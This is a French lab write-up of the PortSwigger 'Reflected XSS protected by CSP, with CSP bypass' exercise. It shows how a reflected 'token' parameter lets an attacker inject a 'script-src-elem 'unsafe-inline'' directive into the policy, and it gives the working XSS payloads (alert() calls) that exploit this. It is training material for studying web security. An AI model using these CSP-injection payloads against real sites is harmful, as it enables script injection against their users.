---
icon: code
---

# XSS avec CSP et technique de contournement

### Reflected XSS protected by CSP, with CSP bypass

{% embed url="https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-csp-bypass" %}

#### Description du laboratoire

Cross-site scripting réfléchi protégé par une Content Security Policy (CSP). Le but est d’exécuter `alert()` en contournant la CSP. La solution prévue fonctionne uniquement sur Chrome.

#### Objectif

Trouver un vecteur XSS réfléchi qui contourne la CSP et appelle la fonction `alert()`.

Observations

* En injectant une balise `<script>` dans le paramètre, la balise apparaît dans le HTML mais le JavaScript ne s’exécute pas :\
  Exemple injecté : `'</h1><script>alert(0)</script>` — la balise est visible mais bloquée par la CSP.

```javascript
' </h1><script>alert(0)</script>
```

<figure><img src="../../.gitbook/assets/image (3060).png" alt=""><figcaption></figcaption></figure>

La CSP autorise uniquement les scripts provenant du même domaine (`'self'`).

<figure><img src="../../.gitbook/assets/image (3061).png" alt=""><figcaption></figcaption></figure>

* Le rapport CSP indique qu’un _token_ est attendu (le paramètre `token` apparaît lié au comportement de la CSP).

<figure><img src="../../.gitbook/assets/image (3062).png" alt=""><figcaption></figcaption></figure>

* En ajoutant `&token=test` dans l’URL, ce paramètre est interprété par l’application.

```
&token=test
```

<figure><img src="../../.gitbook/assets/image (3063).png" alt=""><figcaption></figcaption></figure>

Il est possible d’injecter directement une directive CSP via le paramètre `token`, par exemple :

```
&token=;script-src-elem 'unsafe-inline'
```

la directive est prise en compte

<figure><img src="../../.gitbook/assets/image (3064).png" alt=""><figcaption></figcaption></figure>

Après avoir forcé l’ajout de `script-src-elem 'unsafe-inline'`, l’injection suivante permet l’exécution JavaScript :

```javascript
<script>alert(0)</script>&token=;script-src-elem 'unsafe-inline'
```

<figure><img src="../../.gitbook/assets/image (3065).png" alt=""><figcaption></figcaption></figure>
